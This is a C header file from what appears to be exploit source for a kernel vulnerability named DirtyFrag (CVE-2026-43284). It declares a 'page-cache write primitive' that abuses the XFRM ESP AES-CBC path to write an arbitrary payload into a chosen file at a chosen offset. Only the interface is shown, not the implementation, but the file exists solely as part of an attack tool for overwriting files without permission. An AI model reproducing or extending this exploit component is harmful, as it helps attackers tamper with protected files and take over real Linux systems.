// SPDX-License-Identifier: GPL-2.0-only
// XFRM ESP AES-CBC page-cache write primitive for DirtyFrag (CVE-2026-43284).
#ifndef DWFRAG_XFRM_PAGE_CACHE_WRITER_H
#define DWFRAG_XFRM_PAGE_CACHE_WRITER_H

#include <stddef.h>
#include <stdint.h>

struct xfrm_page_cache_writer {
    int encap_port;
    int sender_port;
    uint32_t spi;
    uint32_t seq;
    uint8_t aes_key[32];
};

void xfrm_page_cache_writer_init(struct xfrm_page_cache_writer *writer,
                                 int encap_port, int sender_port,
                                 uint32_t spi, const uint8_t aes_key[32]);

int xfrm_page_cache_write(struct xfrm_page_cache_writer *writer,
                          const char *path, const uint8_t *payload,
                          size_t len, size_t foff);

#endif
